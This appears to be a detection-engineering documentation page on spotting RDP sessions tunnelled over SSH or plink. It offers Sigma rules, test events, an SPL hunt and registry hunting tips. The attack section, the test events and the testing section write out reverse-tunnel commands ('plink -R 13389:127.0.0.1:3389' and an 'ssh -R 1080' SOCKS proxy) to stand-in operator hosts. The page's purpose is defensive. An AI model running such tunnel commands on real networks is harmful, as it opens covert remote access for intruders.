# RDP tunnelling

> Catch RDP sessions that arrive from loopback through an SSH or plink tunnel, and the tunnel commands that build them.

Source: https://detection.studio/docs/deeper/rdp-tunnelling

An RDP logon can appear to come from the workstation the user signed in to. Check the logon type alongside the source address before you decide whether the logon came through a tunnel.

> [!TIP] Page summary
> - Alert on event 4624 with `LogonType` `10` from `127.0.0.0/8` or `::1`. It fires whatever tool built the tunnel, provided the tunnel forwards to loopback.
> - Add a process rule for `plink` and `ssh` with a remote forward to port 3389 or a reverse SOCKS forward, matching plink by `OriginalFileName`.
> - Exclude servers where admins tunnel RDP through a local OpenSSH server in a [filter file](https://detection.studio/docs/filtering), by host and account.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Security 4624](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624) | Windows creates a logon session on this computer for a user, computer or service | [Audit](https://detection.studio/docs/sources/windows#audit-policy) "Logon" for success |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy). 4688 has no `OriginalFileName`. |

## The attack

A compromised workstation behind NAT can't accept an inbound RDP connection from the internet, so the operator makes the workstation dial out instead. This opens an SSH session to their server and publishes the workstation's RDP port there:

```batch
plink.exe -ssh -P 443 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10
```

They then connect their RDP client to `127.0.0.1:13389` on their own server. The session arrives on the workstation from the far end of the tunnel, which is the workstation itself. Windows OpenSSH does the same with `ssh.exe -R`, and since Windows 10 1809 that binary is signed by Microsoft and already installed.

Event 4624 on the workstation records that logon with `LogonType` `10` (RemoteInteractive) and `IpAddress` `127.0.0.1`, or `::1` when the tunnel resolved `localhost` to IPv6. An RDP session from another host doesn't carry a loopback address. This event catches plink, OpenSSH, chisel and other tunnels that forward to loopback. An operator who forwards to the workstation's own LAN address instead, as in `-R 13389:10.20.30.40:3389`, gets a logon from `10.20.30.40`. The hunt at the end of this page looks for it.

## Common rule failures

Most write-ups show tunnelled RDP arriving from `127.0.0.1`, so the first rule to try matches that address.

```sigma live exercise focus="6-9"
title: RDP logon from loopback
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    IpAddress: '127.0.0.1'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker connects over a plink reverse tunnel", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": true, "_note": "An attacker connects over an OpenSSH tunnel that resolved localhost to IPv6", "EventID": 4624, "LogonType": "10", "IpAddress": "::1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "A user logs on at the console, which Windows also records from 127.0.0.1", "EventID": 4624, "LogonType": "2", "IpAddress": "127.0.0.1", "TargetUserName": "amoss", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "An admin connects with RDP from a jump host", "EventID": 4624, "LogonType": "10", "IpAddress": "192.0.2.25", "TargetUserName": "adm_jdoe", "Computer": "SRV12.contoso.com"}
]
```

The rule misses the IPv6 tunnel. It also alerts on a console logon. Before reading on, try to stop console logons from alerting and catch the IPv6 tunnel.

## How to fix it

> [!SUCCESS]- Show the answer
> Interactive console logons also report `127.0.0.1`. The rule needs `LogonType` `10` to mean RDP. The `cidr` modifier covers the whole `127.0.0.0/8` range, because a tunnel can target `127.0.0.2` as easily as `127.0.0.1`, and a second value covers `::1`. The `kusto@azure_monitor` tab shows the range becoming `ipv4_is_in_range`, which you should check in your own backend. Some convert it to a `127.*` wildcard instead.
>
> The filter file allows loopback RDP on the payroll servers for the admin accounts only. Contoso's platform team reaches those servers through an SSH bastion and forwards RDP to the OpenSSH server running on each one, so their sessions also arrive from loopback.

```sigma live focus="7-14"
title: RDP logon from loopback
id: 8a3f6d29-1c4e-4b7a-9e50-3d2b7f1c6a48
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: '10'
  selection_loopback:
    - IpAddress|cidr: '127.0.0.0/8'
    - IpAddress: '::1'
  condition: all of selection*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker connects over a plink reverse tunnel", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": true, "_note": "An attacker connects over an OpenSSH tunnel that resolved localhost to IPv6", "EventID": 4624, "LogonType": "10", "IpAddress": "::1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "A user logs on at the console, which Windows also records from 127.0.0.1", "EventID": 4624, "LogonType": "2", "IpAddress": "127.0.0.1", "TargetUserName": "amoss", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "An admin connects with RDP from a jump host", "EventID": 4624, "LogonType": "10", "IpAddress": "192.0.2.25", "TargetUserName": "adm_jdoe", "Computer": "SRV12.contoso.com"},
  {"_expect": false, "_note": "An admin reaches a payroll server through the SSH bastion", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "adm_jdoe", "Computer": "PAY01.contoso.com"},
  {"_expect": true, "_note": "An attacker tunnels into the same payroll server as a normal user", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "PAY01.contoso.com"}
]
```
```yaml filter focus="8-10"
title: Contoso payroll servers take RDP through the SSH bastion
logsource:
  product: windows
  service: security
filter:
  rules:
    - 8a3f6d29-1c4e-4b7a-9e50-3d2b7f1c6a48 # RDP logon from loopback
  selection:
    Computer|startswith: 'PAY'
    TargetUserName|startswith: 'adm_'
  condition: not selection
```

Start with event 4624. It identifies the account, and most domains already audit logons. SigmaHQ's [RDP over Reverse SSH Tunnel WFP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_rdp_reverse_tunnel.yml) detects the same pattern in firewall event 5156 by looking for connections between loopback and port 3389. Collecting 5156 means taking in a record for every connection the filtering platform permits.

## The tunnel command

The process rule catches the tunnel being built. That happens before anyone logs on. It follows SigmaHQ's [Potential RDP Tunneling Via Plink](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_plink_susp_tunneling.yml) and [Potential RDP Tunneling Via SSH](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_ssh_rdp_tunneling.yml). Operators rename `plink.exe`, so the process rule also matches the `OriginalFileName` `Plink` that SigmaHQ's renamed-plink rule uses.

```sigma live focus="6-16"
title: RDP forwarded through plink or ssh
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith:
        - '\plink.exe'
        - '\ssh.exe'
    - OriginalFileName: 'Plink'
  selection_cli_rdp:
    CommandLine|contains: ':3389'
  selection_cli_socks:
    CommandLine|re: ' -R \d+( |$)'
  condition: selection_img and 1 of selection_cli_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker publishes the workstation's RDP port with plink over port 443", "Image": "C:\\Users\\Public\\plink.exe", "OriginalFileName": "Plink", "CommandLine": "plink.exe -ssh -P 443 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker renames plink to look like an updater", "Image": "C:\\ProgramData\\Updater\\upd.exe", "OriginalFileName": "Plink", "CommandLine": "upd.exe -ssh -P 22 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker uses the built-in OpenSSH client", "Image": "C:\\Windows\\System32\\OpenSSH\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -N -R 13389:localhost:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker opens a reverse SOCKS proxy into the network with OpenSSH", "Image": "C:\\Windows\\System32\\OpenSSH\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -N -R 1080 tunnel@203.0.113.10"},
  {"_expect": false, "_note": "A developer forwards a database port through the bastion", "Image": "C:\\Windows\\System32\\OpenSSH\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -L 5432:db01.contoso.com:5432 jdoe@bastion.contoso.com"}
]
```

`selection_cli_socks` covers a tunnel that doesn't name port 3389, OpenSSH's reverse dynamic forward. Since OpenSSH 7.6, `ssh -R 1080` with no destination opens a SOCKS proxy on the operator's server that exits through the workstation, so they can reach RDP, SMB and anything else on the internal network without naming a port here. A legitimate reverse SOCKS proxy from a Windows client is rare enough to alert on every one.

An operator can forward a different local port to 3389 with `netsh interface portproxy` first, so the tunnel command doesn't name 3389. SigmaHQ's [RDP Port Forwarding Rule Added Via Netsh.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_netsh_port_forwarding_3389.yml) covers that step, and the loopback logon rule above catches the session either way.

## Severity and blind spots

The logon rule and the tunnel command rule belong at `high`. The logon rule misses three cases. The first is a forward to the workstation's own LAN address, as Sigma can't compare `IpAddress` with the host's address because 4624 doesn't record the host's IP. A weekly hunt covers it instead, joining RDP logons to the asset inventory. This hand-written SPL assumes an `asset_ips` lookup with `host` and `ip` columns.

```spl
index=wineventlog EventCode=4624 Logon_Type=10
| lookup asset_ips host AS ComputerName OUTPUT ip AS host_ip
| where Source_Network_Address=host_ip
| stats count min(_time) AS first max(_time) AS last BY ComputerName, Account_Name, Source_Network_Address
```

A tunnel that ends on a different host also gets past the logon rule. The operator forwards through the workstation to `SRV12:3389`, and the logon on SRV12 comes from the workstation's address. That pivot looks like an ordinary RDP session. The best signal left is a workstation making RDP connections at all, which a host firewall can block.

Reconnecting to a session that was left open is the third miss, as forensic write-ups report `LogonType` `7` there instead of `10`. Event 25 in the hunting tips covers it.

## Hunting tips

A sweep of two registry keys across your workstations finds tunnels built before your process logging started. [Mandiant's RDP tunnelling write-up](https://cloud.google.com/blog/topics/threat-intelligence/bypassing-network-restrictions-through-rdp-tunneling) points to `HKCU\Software\SimonTatham\PuTTY\SshHostKeys`, which holds the host keys plink stores when the operator accepts a server, renamed binary or not, and to `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4`, where `netsh interface portproxy` stores its forwards. SigmaHQ's New PortProxy Registry Entry Added rule watches the second one live.

The Terminal Services logs carry the loopback address too. Use them where logon auditing is missing or the Security log has rolled over. Mandiant lists events 21 (logon) and 25 (reconnection) in `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational`, and mdecrevoisier's rule below reads the address from event 1149 in the RemoteConnectionManager log.

## Testing the rules

The command line rule should alert on this `ssh.exe` command. The connection itself fails. `192.0.2.10` is a documentation address, and the process event is written all the same.

```batch
ssh.exe -N -R 13389:127.0.0.1:3389 nobody@192.0.2.10
```

[Atomic Red Team](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand)'s T1572 test for ngrok runs `ngrok.exe tcp 3389`, which the command line rule doesn't cover. A logon through ngrok also arrives from the local host, but SigmaHQ's ngrok rule expects LocalSessionManager to write its address as `::%16777216`. Check what your 4624 events record before you count on the loopback rule for it.

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [run ngrok](https://detection.studio/labs/replay?test=T1572-4) | 6, up to high |
| [RDP to Remote Host](https://detection.studio/labs/replay?test=T1021.001-1), 0:15 video | 4, up to medium |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [RDP Login from Localhost](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/account_management/win_security_rdp_localhost_login.yml) | SigmaHQ/sigma | Event 4624 type 10 from `127.0.0.1` or `::1`, exact values only, so `127.0.0.2` gets past it |
| [Potential Remote Desktop Tunneling](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_remote_desktop_tunneling.yml) | SigmaHQ/sigma | `:3389` plus an SSH-style switch in any process, whatever the binary is called |
| [Suspicious Plink Port Forwarding](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_plink_port_forwarding.yml) | SigmaHQ/sigma | Plink by its PE `Description` with any `-R` forward, not only to 3389 |
| [New PortProxy Registry Entry Added](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_event/registry_event_portproxy_registry_key.yml) | SigmaHQ/sigma | The `netsh` port proxy written to the registry, whatever tool wrote it |
| [RDP to HTTP or HTTPS Target Ports](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_rdp_to_http.yml) | SigmaHQ/sigma | `svchost.exe` connecting out from source port 3389 to 80 or 443 |
| [RDP tunneling detected](https://github.com/mdecrevoisier/SIGMA-detection-rules/blob/main/windows-rdp/win-rdp-tunneling%20detected%20(native).yaml) | mdecrevoisier/SIGMA-detection-rules | Experimental. Event 1149 with `Param3` `127.0.0.1`, for hosts without logon auditing |
| [RDP tunneling via ngrok detected](https://github.com/mdecrevoisier/SIGMA-detection-rules/blob/main/windows-rdp/win-rdp-tunneling%20ngrok%20detected%20(native).yaml) | mdecrevoisier/SIGMA-detection-rules | Experimental. LocalSessionManager and 1149 addresses that start with `::%`, which the author ties to ngrok |
| [Reverse SSH Tunnel Established via SSH.exe](https://github.com/dcrowder252/threat-hunting-detections/blob/main/intel-hunts/bumblebee-adaptixc2-akira/intel_reverse_ssh_tunnel.yml) | dcrowder252/threat-hunting-detections | Experimental. Any `ssh.exe -R`, written after the Bumblebee and Akira intrusion |

## References

- [SigmaHQ: RDP over Reverse SSH Tunnel WFP](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_rdp_reverse_tunnel.yml)
- [SigmaHQ: Potential RDP Tunneling Via Plink](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_plink_susp_tunneling.yml)
- [SigmaHQ: Potential RDP Tunneling Via SSH](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_ssh_rdp_tunneling.yml)
- [SigmaHQ: RDP Port Forwarding Rule Added Via Netsh.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_netsh_port_forwarding_3389.yml)
- [ATT&CK T1572: Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
- [Mandiant: Bypassing Network Restrictions Through RDP Tunneling](https://cloud.google.com/blog/topics/threat-intelligence/bypassing-network-restrictions-through-rdp-tunneling)
- [The DFIR Report: From Bing Search to Ransomware, Bumblebee and AdaptixC2 Deliver Akira](https://thedfirreport.com/2025/08/05/from-bing-search-to-ransomware-bumblebee-and-adaptixc2-deliver-akira/)
